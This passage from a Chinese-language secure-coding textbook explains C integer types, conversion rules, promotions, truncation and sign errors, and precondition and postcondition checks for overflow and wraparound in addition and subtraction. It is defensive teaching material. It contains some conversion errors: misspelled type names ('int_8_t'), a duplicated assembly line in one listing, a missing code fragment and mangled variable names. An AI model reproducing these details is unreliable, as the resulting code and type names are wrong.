格式化 I/O 函数可用于输入和输出最大位宽整数类型的值。格式字符串中的 `j` 长度修饰符表示，随后的 `d`、`i`、`o`、`u`、`x`、`X` 或 `n` 转换说明符将应用于类型为 `intmax_t` 或 `uintmax_t` 的参数。以下代码保证打印 `x` 的正确值，无论其长度如何，前提是 `mytypedef_t` 是无符号类型：

```
mytypedef_t x;
printf("%ju", (uintmax_t) x);
```

除了程序员定义的类型外，并不要求实现为实现定义的整数类型提供格式长度修饰符。例如，具有实现定义的 48 位整数类型的机器可能不为该类型提供格式长度修饰符。这样的机器仍然必须具有 64 位 `long long`，且 `intmax_t` 至少要那么大。*《CERT C 安全编码标准》*[Seacord 2008]，"INT15-C. 对程序员定义的整数类型的格式化 I/O 使用 `intmax_t` 或 `uintmax_t`"，提供了使用 `intmax_t` 和 `uintmax_t` 类型的此类用法的更多示例。

## intptr_t 和 uintptr_t

C 标准不保证存在足够大以容纳对象指针的整数类型。但是，如果存在这样的类型，其有符号版本称为 `intptr_t`，其无符号版本称为 `uintptr_t`。

对这些类型进行算术运算不保证产生有用的值。例如，指针可能是“功能”（基本上是非顺序哈希值或魔法 Cookie），或者可能是段描述符和段内的偏移量。这些也是可能甚至没有足够大的整数来容纳指针的原因。

因此，你无法对这些东西进行任何可移植的操作。POSIX 的 X/Open 系统接口（XSI）版本要求它们存在，但不要求其算术运算与指针相关时做任何有意义的事情。它们被包含在 C 标准中，是为了允许编写不可移植的代码，例如设备驱动程序中的代码。

## 用于控制宽度的平台无关整数类型

C 在 `<stdint.h>` 和 `<inttypes.h>` 中引入了整数类型，这些类型提供 `typedefs` 以让程序员更好地控制宽度。这些整数类型由实现定义，包括以下类型：

- `int_#_t`、`uint_#_t`，其中 # 表示精确宽度：例如，`int_8_t`、`uint_24_t`
- `int_least#_t`、`uint_least#_t`，其中 # 表示至少为该值的宽度：例如，`int_least32_t`、`uint_least16_t`
- `int_fast#_t`、`uint_fast#_t`，其中 # 表示最快整数类型的至少该值宽度：例如，`int_fast16_t`、`uint_fast64_t`

`<stdint.h>` 头文件还为扩展类型定义了相应最大值（以及有符号类型的最小值）可表示值的常量宏。

## 平台特定整数类型

除了 C 标准定义的整数类型外，供应商通常还会定义平台特定的整数类型。例如，Microsoft Windows API 定义了大量整数类型，包括 `__int8`、`__int16`、`__int32`、`__int64`、`ATOM`、`BOOLEAN`、`BOOL`、`BYTE`、`CHAR`、`DWORD`、`DWORDLONG`、`DWORD32`、`DWORD64`、`WORD`、`INT`、`INT32`、`INT64`、`LONG`、`LONGLONG`、`LONG32`、`LONG64` 等等。

如果你是 Windows 程序员，将经常遇到这些类型。应在适当的地方使用这些类型，但要了解它们的定义方式，尤其是在与不同类型的整数进行操作时组合使用。




### 5.3. 整数转换

### 转换整数

转换是指用于表示由赋值、类型转换或计算所得值的底层类型的更改。

从一种宽度的类型转换为较宽宽度的类型通常会保留数学值。但是，反向转换很容易导致高阶位丢失（或者更糟，当涉及有符号整数类型时），除非值的大小足够小以正确表示。

转换显式地作为强制转换的结果发生，或隐式地根据操作要求发生。例如，当对混合类型执行操作或需要将值转换为适当的参数类型时，会发生隐式转换。

例如，大多数 C 程序员在将无符号 char 加到有符号 char 并将结果存储在 short int 中之前，不会犹豫。在这种情况下，C 编译器会进行必要的转换，以便从程序员的角度来看，操作“即可工作”。虽然隐式转换简化了编程，但也可能导致数据丢失或被误解。本节描述了如何以及何时执行转换，并指出了它们的陷阱。

C 标准规则定义了 C 编译器如何处理转换。这些规则在以下各节中描述，包括整数提升、整数转换等级和常规算术转换。

### 整数转换等级

每个整数类型都有一个整数转换等级，用于确定如何执行转换。

C 标准定义了以下确定整数转换等级的规则：

- 没有两个不同的有符号整数类型具有相同的等级，即使它们具有相同的表示。

- 有符号整数类型的等级大于任何精度较低的有符号整数类型的等级。

- long long int 的等级大于 long int 的等级，long int 的等级大于 int 的等级，int 的等级大于 short int 的等级，short int 的等级大于 signed char 的等级。

- 任何无符号整数类型的等级等于相应的有符号整数类型的等级（如果存在）。

- 任何标准整数类型的等级大于任何具有相同宽度的扩展整数类型的等级。

- _Bool 的等级应小于所有其他标准整数类型的等级。

- char 的等级等于 signed char 和 unsigned char 的等级。

- 任何扩展有符号整数类型相对于另一个具有相同精度的扩展有符号整数类型的等级是实现定义的，但仍受其他确定整数转换等级规则的约束。

- 对于所有整数类型 T1、T2 和 T3，如果 T1 的等级大于 T2 且 T2 的等级大于 T3，则 T1 的等级大于 T3。

C 标准建议，用于 size_t 和 ptrdiff_t 的类型不应具有大于 signed long int 的整数转换等级，除非实现支持足够大的对象以使此操作成为必要。

整数转换等级提供了一种整数类型的标准等级顺序，用于确定计算的公共类型。

### 整数提升

当在需要 int 或 unsigned int 的表达式中使用具有整数类型的对象或表达式，且其整数转换等级小于或等于 int 和 unsigned int 的等级时，会对其进行提升。整数提升作为常规算术转换的一部分应用。

整数提升保留值，包括符号。如果原始较小类型的所有值都可以表示为 int：

- 原始较小类型的值转换为 int。

- 否则，它转换为 unsigned int。

以下代码片段说明了整数提升的用法：

```
1 int sum;
2 char c1, c2;
3 sum = c1 + c2;
```

整数提升规则要求将此示例中每个变量（c1 和 c2）的值提升到 int 类型。

两个 int 类型的值相加，生成一个 int 类型的值，并将结果存储在整数类型的变量 sum 中。

执行整数提升是为了避免因中间值溢出而导致的算术错误，并以体系结构的自然大小执行操作。在以下代码段中，c1 的值乘以 c2 的值，乘积根据运算符优先级规则除以 c3 的值。编译器在实际实现中有权重新排序这些子表达式的求值。

单击此处查看代码图像

```cpp
signed char cresult, c1, c2, c3;
c1 = 100;
c2 = 3;
c3 = 4;
cresult = c1 * c2 / c3;
```

如果按此顺序求值表达式，而不进行整数提升，则在 signed char 由 8 位补码表示的平台上，c1 和 c2 的乘法会导致 signed char 类型溢出，因为操作结果超过了这些平台上 signed char 的最大值（+127）。但是，由于整数提升，c1、c2 和 c3 被转换为 int（其最小范围为 -32,767 到 +32,767），整个表达式求值成功。然后将结果值截断并存储在 cresult 中。由于结果在 signed char 类型的范围内，截断不会导致数据丢失或被误解。

另一个示例是将按位取补运算符 ~ 应用于 unsigned char 类型的值：

单击此处查看代码图像

```cpp
unsigned char uc = UCHAR_MAX; // 0xFF
int i = ~uc;
```

例如，在 x86-32 架构上，uc 被赋值为 0xFF。当 uc 用作取补运算符的操作数时，它通过零扩展到 32 位被提升为 signed int：

```
0x000000FF
```

该值的取补为

```
0xFFFFFF00
```

因此，在此平台上，此操作始终生成 signed int 类型的负值。

### 常规算术转换

常规算术转换是一组规则，用于在以下情况下提供一种机制以产生公共类型（技术上称为公共实数类型）：

- * 二元运算符的两个操作数平衡到公共类型
- * 条件运算符 (?:) 的第二个和第三个参数平衡到公共类型

平衡转换涉及两个不同类型的操作数。一个或两个操作数可能被转换。许多接受整数操作数的运算符使用常规算术转换执行转换，包括 *, /, %, +, -, >>, <<, <, <=, >, >=, ==, !=, &, ^, | 和条件运算符 ?:。在对两个操作数执行整数提升后，将以下规则应用于提升后的操作数：

- 1. 如果两个操作数具有相同的类型，则不需要进一步转换。
- 2. 如果两个操作数都具有有符号整数类型或都具有无符号整数类型，则将整数转换等级较低的操作数转换为等级较高的操作数的类型。例如，如果将有符号 int 操作数与有符号 long 操作数平衡，则将有符号 int 操作数转换为有符号 long。
- 3. 如果具有无符号整数类型的操作数的等级大于或等于另一个操作数类型的等级，则将有符号整数类型的操作数转换为具有无符号整数类型的操作数的类型。例如，如果将有符号 int 操作数与无符号 int 操作数平衡，则将有符号 int 操作数转换为无符号 int。
- 4. 如果具有有符号整数类型的操作数的类型可以表示具有无符号整数类型的操作数的类型的所有值，则将具有无符号整数类型的操作数转换为具有有符号整数类型的操作数的类型。例如，如果将 64 位补码有符号 long 操作数与 32 位无符号 int 操作数平衡，则将无符号 int 操作数转换为有符号 long。
- 5. 否则，两个操作数都转换为具有有符号整数类型的操作数的类型对应的无符号整数类型。

### 从无符号整数类型转换

将较小的无符号整数类型转换为较大的无符号整数类型始终是安全的，并通过零-


扩展该值。

当表达式包含不同宽度的无符号整数操作数时，C 标准要求每个操作的结果具有其操作数中较宽者的类型（和表示范围）。只要相应的数学运算产生的结果在结果类型的可表示范围内，所得表示值即为该数学值。

当数学结果值无法在结果类型中表示时会发生什么？

## 无符号，精度丢失

仅针对无符号整数类型，C 规定该值模 2^w(type) 取余，即比结果类型所能表示的最大值大 1 的数。

假设以下声明针对 w(unsigned char) 为 8 的实现进行编译：

```
unsigned int ui = 300;
unsigned char uc = ui;
```

当 uc 被赋予 ui 中存储的值时，值 300 模 2^8 取余，即 300 - 256 = 44。

将无符号整数类型中的值转换为较窄宽度，定义明确为模较窄宽度取余。这是通过截断较大值并保留低位来实现的。如果值无法在新类型中表示，则会丢失数据。如果程序员未预料到这种可能性，可能会发生编程错误或漏洞。

任何大小的有符号和无符号整数类型之间的转换，当值无法在新类型中表示时，都可能导致数据丢失或被误解。

## 无符号转有符号

当将大无符号值转换为相同宽度的有符号类型时，C 标准规定，当起始值在新（有符号）类型中不可表示时：

- 结果是实现定义的，或
- 引发一个实现定义的信号。

至少，依赖实现定义的行为是一个移植问题，如果程序员未预料到，则可能是错误的来源。

常见的实现是不引发信号但保留位模式，因此不会丢失数据。在这种情况下，高位成为符号位。如果符号位被置位，则值的符号和大小都会改变。例如，如果无符号 int 值为 UINT_MAX - 1，如图 5.4 所示，则相应的有符号值为 -2。

![](img/306ff08bf9633cc820247ee762b7c9da_161_0.png)

图 5.4. 无符号转补码转换

从无符号类型转换为有符号类型时，可能发生类型范围错误，包括数据丢失（截断）和符号丢失（符号错误）。当大无符号整数转换为较小的有符号整数类型时，值会被截断，高位成为符号位。所得值可能为负或正，取决于截断后高位的值。如果值无法在新类型中表示，则会丢失（或误解）数据。如果程序员未预料到这种可能性，可能会发生编程错误或漏洞。

以下示例在大多数实现中会导致截断错误：

![](img/306ff08bf9633cc820247ee762b7c9da_162_0.png)

```
unsigned long int ul = ULONG_MAX;
signed char sc;
sc = (signed char)ul; /* cast eliminates warning */
```

从无符号类型转换为有符号类型时，应验证范围。例如，在从 unsigned long int 转换为 signed char 时，可以使用以下代码：

![](img/306ff08bf9633cc820247ee762b7c9da_162_1.png)

```
unsigned long int ul = ULONG_MAX;
signed char sc;
if (ul <= SCHAR_MAX) {
    sc = (signed char)ul; /* use cast to eliminate warning */
}
else {
    /* handle error condition */
}
```

表 5.8 总结了 x86-32 架构中无符号整数类型的转换。

| 来源 | 目标 | 方法 | 潜在后果 |
|---|---|---|---|
| unsigned char | signed char | 保留位模式；高位成为符号位 | 数据被误解 |
| unsigned char | short | 零扩展 | 始终安全 |
| unsigned char | long | 零扩展 | 始终安全 |
| unsigned char | unsigned short | 零扩展 | 始终安全 |
| unsigned char | unsigned long | 零扩展 | 始终安全 |
| unsigned short | signed char | 保留低序字节（8 位） | 数据丢失或被误解 |
| unsigned short | short | 保留位模式；高位成为符号位 | 数据被误解 |
| unsigned short | long | 零扩展 | 始终安全 |
| unsigned short | unsigned char | 保留低序字节（8 位） | 数据丢失或被误解 |
| unsigned long | signed char | 保留低序字节（8 位） | 数据丢失或被误解 |
| unsigned long | short | 保留低序字（16 位） | 数据丢失或被误解 |
| unsigned long | long | 保留位模式；高位成为符号位 | 数据被误解 |
| unsigned long | unsigned char | 保留低序字节（8 位） | 数据丢失 |
| unsigned long | unsigned short | 保留低序字（16 位） | 数据丢失 |

此表不包括 signed/unsigned int（在 x86-32 上与 long 大小相同）和 signed/unsigned long long。

## 来自有符号整数类型的转换

较小的有符号整数类型到较大的有符号整数类型的转换始终安全，并在补码表示中通过符号扩展值来实现。

### 有符号，精度丢失

将有符号整数类型中的值转换为较窄宽度的结果是实现定义的，或可能引发实现定义的信号。常见的实现是截断到较小的大小。在这种情况下，所得值可能为负或正，取决于截断后高位的值。如果值无法在新类型中表示，则会丢失（或误解）数据。如果程序员未预料到这种可能性，可能会发生编程错误或漏洞。

例如，对于 `int` 宽度大于 `short` 宽度的实现，以下代码具有实现定义的行为或可能引发实现定义的信号：

单击此处查看代码图像

```c
signed long int sl = LONG_MAX;
signed char sc = (signed char)sl; /* cast eliminates warning */
```

对于典型的 `sc` 被截断的实现，`sc = -1`。

从有符号类型转换为精度较低的有符号类型时，应验证范围。例如，可以使用以下代码从 `signed int` 转换为 `signed char`：

单击此处查看代码图像

```
1 signed long int sl = LONG_MAX;
2 signed char sc;
3 if ((sl < SCHAR_MIN) || (sl > SCHAR_MAX)) {
/* handle error condition */
}
else {
sc = (signed char)sl; /* use cast to eliminate warning */
}
```

从精度较高的有符号类型转换为精度较低的有符号类型，需要同时检查上界和下界。

### 有符号转无符号

当对无符号和有符号整数类型进行操作时，常规算术转换确定公共类型，其宽度至少为所涉及的最宽类型的宽度。C 要求，如果数学结果在该宽度内可表示，则生成该值。当有符号整数类型转换为无符号整数类型时，会反复加减新类型的宽度（2^N），以将结果带入可表示范围。

当有符号整数值转换为等宽或更宽的无符号整数值，且有符号整数的值不为负时，值保持不变。例如，在使用补码时，转换为更宽的整数是通过对有符号值进行符号扩展来完成的。

例如，以下代码将 `c`（一个有符号整数）的值与 `ui`（在 x86-32 上大小更大的无符号整数）的值进行比较：

单击此处查看代码图像

```
unsigned int ui = ULONG_MAX;
signed char c = -1;
if (c == ui) {
puts("Why is -1 = 4,294,967,295???");
}
```

由于整数提升，`c` 被转换为值为 `0xFFFFFFFF`（即 4,294,967,295）的 `unsigned int`。这是比较负值和无符号值时固有问题的一个很好示例。

从有符号类型转换为无符号类型时，可能发生类型范围错误，包括数据丢失（截断）和符号丢失（符号错误）。以下代码会导致符号丢失：

单击此处查看代码图像

```c
signed int si = INT_MIN;
unsigned int ui = (unsigned int)si; /* cast eliminates warning */
```

当有符号整数类型转换为等宽的无符号整数类型时，不会丢失数据，因为位模式被保留。然而，高位失去了作为符号位的功能。如果有符号整数的值不为负，则值保持不变。如果值为负，则所得无符号值将被评估为一个大的有符号整数。例如，如果有符号值为 -2，如图 5.5 所示，则相应的 unsigned int 值为 UINT_MAX - 1。





![](img/306ff08bf9633cc820247ee762b7c9da_164_0.png)

图 5.5. 补码转无符号转换

将有符号类型转换为无符号类型时，应验证范围。例如，在从 signed int 转换为 unsigned int 时，可以使用以下代码：

点击此处查看代码图像

```
1 signed int si = INT_MIN;
2 unsigned int ui;
3
4 if (si < 0) {
5     /* handle error condition */
6 }
7 else {
8     ui = (unsigned int)si; /* cast eliminates warning */
9 }
```

表 5.9 总结了 x86-32 平台上有符号整数类型的转换。由于在此架构中 int 和 long 均具有 32 位精度，因此表中省略了从 signed int 的转换。

表 5.9. x86-32 平台上的有符号整数类型转换

| From | To | Method | Potential Consequence |
|---|---|---|---|
| signed char | short | 符号扩展 | 始终安全 |
| char | long | 符号扩展 | 始终安全 |
| char | unsigned char | 保留位模式；高阶位丧失符号位功能 | 数据被误解 |
| char | unsigned short | 符号扩展至 short；将 short 转换为 unsigned short | 数据被误解 |
| char | unsigned long | 符号扩展至 unsigned long；将 long 转换为 unsigned long | 数据被误解 |
| short | signed char | 保留低序字节（8 位） | 数据丢失 |
| short | long | 符号扩展 | 始终安全 |
| short | unsigned char | 保留低序字节（8 位） | 数据丢失或被误解 |
| short | unsigned short | 保留位模式；高阶位丧失符号位功能 | 数据被误解 |
| short | unsigned long | 符号扩展至 long；将 long 转换为 unsigned long | 数据被误解 |
| long | signed char | 保留低序字节（8 位） | 数据丢失 |
| long | short | 保留低序字（16 位） | 数据丢失 |
| long | unsigned char | 保留低序字节（8 位） | 数据丢失或被误解 |
| long | unsigned short | 保留低序字（16 位） | 数据丢失或被误解 |
| long | unsigned long | 保留位模式；高阶位丧失符号位功能 | 数据被误解 |

## 转换影响

隐式转换简化了 C 语言编程。但是，转换可能导致数据丢失或被误解。应避免导致以下结果的转换：

- 值丢失：转换到无法表示该值大小的类型
- 符号丢失：从有符号类型转换为无符号类型导致符号丢失

对于所有数据值和所有符合标准的实现，唯一保证安全的整数类型转换是转换为同符号性的更宽类型。

### 5.4. 整数运算

整数运算可能导致溢出、回绕和截断等异常条件错误。当运算结果无法表示在运算产生的类型中时，就会发生异常条件。表 5.10 指示对整数值执行操作时可能出现哪些异常条件。未包括在平衡操作数到共同类型时应用的常规算术转换导致的错误。

表 5.10. 异常条件

| Operator | Exceptional Condition(s) | Operator | Exceptional Condition(s) | Operator | Exceptional Condition(s) | Operator | Exceptional Condition(s) |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| + | 溢出，回绕 | -= | 溢出，回绕，截断 | << | 溢出，回绕 | < | 无 |
| - | 溢出，回绕 | *= | 溢出，回绕，截断 | >> | 无* | > | 无 |
| * | 溢出，回绕 | /= | 溢出，截断 | & | 无 | >= | 无 |
| % | 溢出 | <<= | 溢出，回绕，截断 | ^ | 无 | == | 无 |
| ++ | 溢出，回绕 | >>= | 截断* | ~ | 无 | != | 无 |
| -- | 溢出，回绕 | &= | 截断 | ! | 无 | && | 无 |
| = | 截断 | |= | 截断 | un + | 无 | || | 无 |
| += | 溢出，回绕，截断 | ^= | 截断 | un - | 溢出，回绕 | ?: | 无 |

*虽然 C 标准不将其归类为异常条件，但对负值进行右移会产生实现定义的结果。

从本表可以看出，大多数整数运算都会导致异常条件，即使在不发生类型强制转换的情况下也是如此。对安全性尤其重要的是，来自不可信来源的整数值若以以下任何方式使用：

- 作为数组索引
- 在任何指针运算中
- 作为对象的长度或大小
- 作为数组的边界（例如，循环计数器）
- 作为内存分配函数的参数
- 在安全关键代码中

在以下各节中，我们将研究整数运算，讨论可能产生的异常条件，并回顾有效的缓解策略。将描述这些整数运算的高级语义（由 C 标准定义）以及这些运算在 x86-32 上的特定实现。将根据需要描述有符号溢出和无符号回绕的前置条件和后置条件测试。

### 赋值

在简单赋值 (=) 中，右操作数的值将转换为赋值表达式的类型，并替换左操作数所指定对象中存储的值。这些转换是隐式发生的，并且常常是微妙错误的根源。

在以下程序片段中，函数 f() 返回的 int 值在存储到 char 时可能被截断，然后在比较前转换回 int 宽度：

```
1 int f(void);
2 char c;
3 /* ... */
4 if ((c = f()) == -1)
5 /* ... */
```

在“plain”char 与 unsigned char 具有相同值范围（且 char 比 int 窄）的实现中，转换结果不可能为负，因此比较的操作数永远不会相等。因此，为了完全可移植性，变量 c 应声明为 int。

在以下程序片段中，i 的值转换为赋值表达式 c = i 的类型，即 char 类型：

```
1 char c;
2 int i;
3 long l;
4 l = (c = i);
```

然后，括号内表达式的值将转换为外部赋值表达式的类型，即 long int 类型。在此系列赋值之后，如果 i 的值不在 char 范围内，则比较 c == i 不会为真。

从无符号整数赋值给有符号整数，或从有符号整数赋值给等宽无符号整数，可能导致结果值被误解。在以下程序片段中，一个负有符号值被转换为等宽无符号类型：

点击此处查看代码图像

```
1 int si = -3;
2 unsigned int ui = si;
3 printf("ui = %u\n", ui); /* ui = 65533 */
```

由于新类型是无符号的，该值通过反复加上或减去新类型所能表示的最大值加 1，直到该值落在新类型范围内来进行转换。如果以无符号值访问，结果值会被误解为一个大的正值。

在大多数实现中，可以通过反转操作轻松恢复原始值：

点击此处查看代码图像

```
si = ui;
printf("si = %d\n", si); /* si = -3 */
```

但是，由于结果值无法表示为有符号 int，结果是实现定义的，或者会引发实现定义的信号。在大多数情况下，此代码不会导致错误。但与其关注平台特定转换的细节，不如专注于为每个预定用途选择适当的宽度和符号性，并确保不超过类型限制。这样，您就无需担心实现定义的行为。

截断是由于从宽度较大的类型赋值或强制转换到宽度较小的类型而发生的。如果值无法在结果类型中表示，可能会丢失数据。例如，在以下程序片段中，将 c1 和 c2 相加会产生一个超出 unsigned char 范围的值（在 unsigned char 使用 8 位表示的实现中，即 2^8 – 1，或 255）：

```
1 unsigned char sum, c1, c2;
2 c1 = 200;
3 c2 = 90;
4 sum = c1 + c2;
```

假设在此实现中，所有 unsigned char 类型的值都可以表示为 int，则该值将转换为 int。加法在没有回绕的情况下成功，但赋值给 sum 会导致截断，因为 unsigned char 类型的宽度小于加法结果的宽度。由于转换是到无符号类型，因此此操作的结果是明确定义的，但如果程序员期望数学结果，则可能是错误。

假设 signed int 宽度为 32 位，signed char 宽度为 8 位，并且补码表示如下程序片段所示：



11111111 11111111 11111111 10000000

在这种情况下，符号扩展保留了该值（SCHAR_MIN，即 -128）。

可以使用适当的强制转换来恢复数据：

```
si = (unsigned char) sc;
```

但这假设程序员故意将其截断为太小以无法表示该值的整数大小。这样做不是推荐的做法，并且很可能是一个错误。

## 加法

加法可用于添加两个算术操作数或一个指针和一个整数。如果两个操作数都是算术类型，则对它们执行常规算术转换。二元 + 运算符的结果是操作数之和。

自增等同于加 1。当将具有整数类型的表达式添加到指针时，结果是一个指针。

这称为指针运算，本章不予介绍。

两个整数相加的结果总可以使用比两个操作数中较大者的宽度多 1 位来表示。例如，假设一个 8 位二进制补码 signed char 类型，SCHAR_MIN 的最小值为 -128。对于此实现，SCHAR_MIN + SCHAR_MIN = -256，可以表示为一个 9 位二进制补码值。因此，任何整数运算的结果都可以表示在宽度大于较大加数宽度的任何类型中。

如果结果值无法在分配给整数表示的位数中表示，则整数加法可能导致溢出或回绕。

x86-32 指令集包含一种 add 指令，形式为 add destination,source。该指令将第一个（目标）操作数添加到第二个（源）操作数，并将结果存储在目标操作数中。目标操作数可以是寄存器或内存位置，源操作数可以是立即数、寄存器或内存位置。例如，add ax,bx 将 16 位 bx 寄存器添加到 16 位 ax 寄存器，并将和留在 ax 寄存器中 [Intel 2010]。

x86-32 上会检测并报告加法操作产生的有符号和无符号加法溢出条件。x86-32 指令（包括 add 指令）会在标志寄存器中设置标志，如图 5.6 所示。

![](img/306ff08bf9633cc820247ee762b7c9da_168_0.png)

(图 5.6. x86-32 的标志寄存器布局)

二进制补码系统的优势在于，加减电路不需要检查操作数的符号来确定是加还是减。这意味着，对于 x86-32 等二进制补码架构，一条指令既可用于加法也可用于减法，适用于有符号和无符号值。因此，add 指令会对有符号和无符号操作数的结果进行求值，并分别设置 OF 和 CF 以指示有符号或无符号结果中的溢出或进位。虽然每次加法操作都会设置 OF 和 CF，但无符号加法后 OF 没有意义，有符号加法后 CF 没有意义。

例如，Microsoft Visual C++ 编译器为两个有符号 int 值 si1 和 si2 的加法生成以下指令：

```
1  si1 + si2
2  mov eax, dword ptr [si1]
3  add eax, dword ptr [si2]
```

并且为两个无符号 int 值 ui1 和 ui2 的加法生成完全相同的指令：

```
1 ui1 + ui2
2 mov eax, dword ptr [ui1]
3 add eax, dword ptr [ui2]
```

在每种情况下，第一个加数都被移入 32 位 eax 寄存器，然后加到第二个加数上。

在 x86-32 上，64 位有符号 long long 和无符号 long long 的加法需要两条独立的加法指令：

```
01 sll = s111 + s112;
02 mov eax, dword ptr [s111]
03 add eax, dword ptr [s112]
04 mov ecx, dword ptr [ebp-8]
05 adc ecx, dword ptr [ebp-18h]
06 ull = u111 + u112;
07 mov eax, dword ptr [u111]
08 add eax, dword ptr [u112]
09 mov ecx, dword ptr [ebp-28h]
10 adc ecx, dword ptr [ebp+38h]
```

add 指令添加低序 32 位。如果此加法回绕，额外的进位位将存储在 CF 中。然后 adc 指令添加高序 32 位，以及进位位的值，以生成正确的 64 位和。

## 避免或检测由加法导致的有符号溢出

在 C 中，有符号整数溢出是未定义行为，允许实现静默回绕（最常见的行为）、陷阱、饱和（保持在最大值/最小值）或执行实现选择的任何其他行为。

## 使用状态标志进行后条件测试

在 x86-32 汇编级别，可以在执行 add 指令（32 位情况）或 adc 指令（64 位情况）后，使用 jo 指令（如果溢出则跳转）或 jno 指令（如果未溢出则跳转）来检测有符号溢出。

这允许创建一个算术函数库，用于检查溢出标志的状态并返回状态码以指示何时发生溢出。以下函数将允许在这样的库中添加有符号 int 值：

```
01 _Bool add_int(int lhs, int rhs, int *sum) {
02 __asm {
03 mov eax, dword ptr [lhs]
04 add eax, dword ptr [rhs]
05 mov ecx, dword ptr [sum]
06 mov dword ptr [ecx], eax
07 jo short j1
08 mov al, 1 // 1 is success
09 jmp short j2
10 j1:
11 xor al, al // 0 is failure
12 j2:
13 }
14 }
```

虽然它有效，但该解决方案存在许多问题。首先，函数实现依赖于编译器特定的扩展（在此例中为 Microsoft 的）来在 C 程序中包含汇编语言指令。其次，此代码依赖于 x86-32 指令集，因此不可移植。第三，据报道，这种方法在优化代码中性能较差，因为编译器无法优化汇编语言指令。最后，这种方法难以使用，因为它阻止了使用标准内联算术。例如，以下代码：

```
1 int a = /* ... */;
2 int b = /* ... */;
3
4 int sum = a + b + 3;
```

需要按如下方式实现：

```
1 int a = /* ... */;
2 int b = /* ... */;
3
4 if ( add_int(a, b, &sum) && add_int(sum, 3, &sum) ) {
5 /* ok */
6 }
7   else {
8   /* overflow */
9   }
```

## 前条件测试，二进制补码

消除整数异常条件的另一种方法是在操作之前测试操作数的值以防止溢出。这种测试对于有符号整数溢出尤其重要，后者是未定义行为，在某些架构上可能导致陷阱（例如，x86-32 上的除法错误）。这些测试的复杂性差异很大。

以下代码对操作数的加法执行前条件测试，以确保不发生溢出。它采用的原理是：当两个操作数符号相同而结果符号相反时，即发生了加法溢出。它还利用了无符号整数操作在 C 中会回绕的事实，因此可以用来检测有符号溢出，而不会有造成陷阱的危险。

```
01   signed int si1, si2, sum;
02
03   /* Initialize si1 and si2 */
04
05   unsigned int usum = (unsigned int)si1 + si2;
06
07   if ((usum ^ si1) & (usum ^ si2) & INT_MIN) {
08   /* handle error condition */
09   } else {
10   sum = si1 + si2;
11   }
```

异或可以被视为对每个单独位的“不相等”运算符。我们只关心符号位，因此使用仅设置符号位的 INT_MIN 进行掩码。

此解决方案仅适用于使用二进制补码表示的架构。虽然大多数现代平台使用这种表示类型，但最好不要引入不必要的平台依赖。（参见 The CERT C Secure Coding Standard [Seacord 2008]，“MSC14-C. 不要引入不必要的平台依赖。”）此解决方案也可能比后条件测试更昂贵，尤其是在 RISC CPU 上。

## 前条件测试，通用

以下代码测试可疑的加法操作，以确保无论使用何种表示都不会发生溢出。

```
01   signed int si1, si2, sum;
02
03   /* Initialize si1 and si2 */
04
05   if ((si2 > 0 && si1 > INT_MAX - si2) ||
06   (si2 < 0 && si1 < INT_MIN - si2)) {
07   /* handle error condition */
08   }
09   else {
10   sum = si1 + si2;
11   }
```

此解决方案更易读且更具可移植性，但可能不如特定于二进制补码表示的解决方案高效。

## 从较大类型向下转换

任何两个宽度为 w 的有符号整数值的真实和总可以用 w+1 位表示，如图 5.7 所示。

| 操作数：w 位 | U | | [ ] [ ] ... [ ] |
|---|---|---|---|
| 真实和：w+1 位 | + | V | [ ] [ ] ... [ ] |
| u + v | | | [■] [ ] ... [ ] |

图 5.7. 任何两个有符号整数值的真实和

因此，在更宽的类型中执行加法总会成功。在向下转换到原始类型之前，可以对结果值进行范围检查。

通常，此解决方案在 C 中依赖于实现，因为标准不保证任何单一标准



整数类型大于另一个。

## 避免或检测由加法导致的回绕

当两个无符号值相加且操作数之和大于结果类型所能存储的最大值时，可能会发生回绕。尽管C标准将无符号整数回绕定义为具有模运算行为，但意外的回绕已导致众多软件漏洞。

## 使用状态标志的后条件测试

在x86-32汇编级别，可以使用`jc`指令（如果进位则跳转）或`jnc`指令（如果不进位则跳转）来检测无符号溢出。这些条件跳转指令在32位情况下放置在`add`指令之后，在64位情况下放置在`adc`指令之后。例如，以下函数可用于添加两个`size_t`类型的值：

单击此处查看代码图像

```
01 __Bool add_size_t(size_t lhs, size_t rhs, size_t *sum) {
02   __asm (
03       mov eax, dword ptr [lhs]
04       add eax, dword ptr [rhs]
05       mov ecx, dword ptr [sum]
06       mov dword ptr [ecx], eax
07       jc short j1
08       jc short j1 // 1 is success
09       mov al, 1 // 1 is success
10       jmp short j2
11   j1:
12       xor al, al // 0 is failure
13   j2:
14   };
15 }
```

通过测试状态标志来检测回绕，与检查有符号溢出的状态标志存在完全相同的问题。

## 前条件测试

以下代码对加法的操作数执行前条件测试，以保证不存在回绕的可能性：

单击此处查看代码图像

```
01 unsigned int ui1, ui2, usum;
02
03 /* Initialize ui1 and ui2 */
04
05 if (UINT_MAX - ui1 < ui2) {
06   /* handle error condition */
07 }
08
09 else {
10   usum = ui1 + ui2;
11 }
```

## 后条件测试

后条件测试在操作执行后进行，然后测试结果值以确定其是否在有效范围内。如果异常条件可能导致表面上有效的值，则此方法无效；然而，无符号加法始终可以测试回绕。

以下代码执行后条件测试，以确保由两个无符号int类型加数相加得到的和`usum`不小于第一个操作数，否则将表明已发生回绕：

单击此处查看代码图像

```
01 unsigned int ui1, ui2, usum;
02
03 /* Initialize ui1 and ui2 */
04
05 usum = ui1 + ui2;
06
07 if (usum < ui1) {
08   /* handle error condition */
09 }
```

## 减法

与加法类似，减法是一种加法操作。对于减法，两个操作数必须具有算术类型或指向兼容对象类型的指针。也可以从指针中减去一个整数。递减相当于减去1。在本节中，我们仅关注两个整数值的减法。

## 使用状态标志的后条件测试

x86-32指令集包括sub（减去）和sbb（带借位减去）。sub指令从目标操作数中减去源操作数，并将结果存储在目标操作数中。目标操作数可以是寄存器或内存位置，源操作数可以是立即数、寄存器或内存位置。但是，目标操作数和源操作数不能同时是内存位置。

sbb指令通常作为多字节或多字减法的一部分执行，其中sub指令后跟sbb指令。sbb指令将源操作数（第二个操作数）和进位标志相加，然后从目标操作数中减去结果。减法的结果存储在目标操作数中。进位标志表示来自先前减法的借位。

sub和sbb指令设置溢出标志和进位标志，分别指示有符号和无符号结果中的溢出。

x86-32架构的减法与加法类似。例如，Microsoft Visual C++编译器为两个signed long long类型值的减法生成以下指令：

单击此处查看代码图像

```
1 s111 - s112
2
3 mov eax, dword ptr [s111]
4 sub eax, dword ptr [s112]
5 mov ecx, dword ptr [ebp-0E0h]
6 sbb ecx, dword ptr [ebp-0F0h]
```

